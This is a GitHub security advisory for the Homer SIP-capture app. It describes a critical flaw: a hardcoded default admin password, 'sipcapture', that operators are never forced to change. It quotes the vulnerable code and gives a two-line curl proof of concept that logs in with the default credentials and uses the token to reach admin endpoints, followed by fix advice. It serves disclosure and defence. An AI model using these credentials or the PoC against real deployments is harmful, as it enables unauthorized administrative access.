---
id: "ghsa-6xp5-7rcx-xfgx"
title: "GHSA-6xp5-7rcx-xfgx: Homer: Hardcoded Default Admin Password 'sipcapture' With No Forced Change on First Login"
aliases:
  - "GHSA-6xp5-7rcx-xfgx"
  - "CVE-2026-62252"
order: 79738992
ghsa:
  id: "GHSA-6xp5-7rcx-xfgx"
  severity: "CRITICAL"
  published: "2026-10-07T16:12:02Z"
  modified: "2026-10-07T16:12:02Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/sipcapture/homer-app"
  cwes:
    - "CWE-798"
---

# GHSA-6xp5-7rcx-xfgx: Homer: Hardcoded Default Admin Password 'sipcapture' With No Forced Change on First Login

| Field | Value |
| --- | --- |
| Advisory | GHSA-6xp5-7rcx-xfgx |
| Aliases | CVE-2026-62252 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-798](https://cwe.mitre.org/data/definitions/798.html) |
| Published | 2026-10-07T16:12:02Z |
| Modified | 2026-10-07T16:12:02Z |
| Reviewed by GitHub | 2026-10-07T16:12:02Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/sipcapture/homer-app | introduced 0, fixed 0.0.0-20260625091610-b2e942031ff8 |  |

## Details

##### Summary
On every fresh Homer deployment using internal authentication, the bootstrap process automatically creates an `admin` account with the password `sipcapture` (stored as a legacy SHA-256 hex hash). There is no first-login forced-change mechanism. Any attacker who reaches the login endpoint immediately gains full administrative access.

##### Details
**`config/config.go` lines 858-861:**
```go
// DefaultInternalAuthPasswordHash is the SHA-256 hex digest of the default
// bootstrap password (cleartext: sipcapture).
const DefaultInternalAuthPasswordHash = "883ffc1f37fd0fe542b0fb9740035c4383e7d976c411161d24e62edace280f90"
```

**`coordinator/services/auth_bootstrap.go` lines 20-71:** `EnsureBootstrapAdminUser()` runs at startup. If no admin user exists, it inserts a row with `username=admin`, `password_hash=DefaultInternalAuthPasswordHash`. No `force_change`, no `first_login` flag, no expiry is set.

**`coordinator/services/auth_bootstrap_test.go` line 114** confirms the plaintext:
```go
u, err := svc.Authenticate(ctx, "admin", "sipcapture")
```

**`passwordhash/password.go` lines 36-45:** Legacy SHA-256 hex hashes are accepted via `legacySHA256HexEqual`, so the default credential is functional on any deployment.

##### PoC
```bash
# Authenticate with default credentials — works on any fresh Homer deployment
curl -s -X POST http://<homer-host>/api/v3/auth \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"sipcapture"}'
# Response: {"token":"<admin-jwt>","data":{"userGroup":"admin"}}

# Use the token to access all admin functionality
curl -H "Authorization: Bearer <admin-jwt>" http://<homer-host>/api/v3/users
```

##### Impact
Use of Hard-coded Credentials (CWE-798). Any attacker who can reach a freshly deployed Homer instance gains immediate full administrative access using the publicly documented default password, with no lockout, rate limiting, or forced password change required.

##### Fix
Remove the hardcoded `DefaultInternalAuthPasswordHash` constant. Require operators to provide a hashed admin password in the configuration file. Alternatively, generate a random password on first startup, print it to stdout once, and immediately force a change on first login.

If possible, please apply for a CVE number when posting.

## References

- WEB: <https://github.com/sipcapture/homer/security/advisories/GHSA-6xp5-7rcx-xfgx>
- WEB: <https://github.com/sipcapture/homer/pull/838>
- WEB: <https://github.com/sipcapture/homer/commit/b2e942031ff8cd7435a244ebef306ee97d16b809>
- PACKAGE: <https://github.com/sipcapture/homer>
- WEB: <https://github.com/sipcapture/homer/releases/tag/11.0.283>
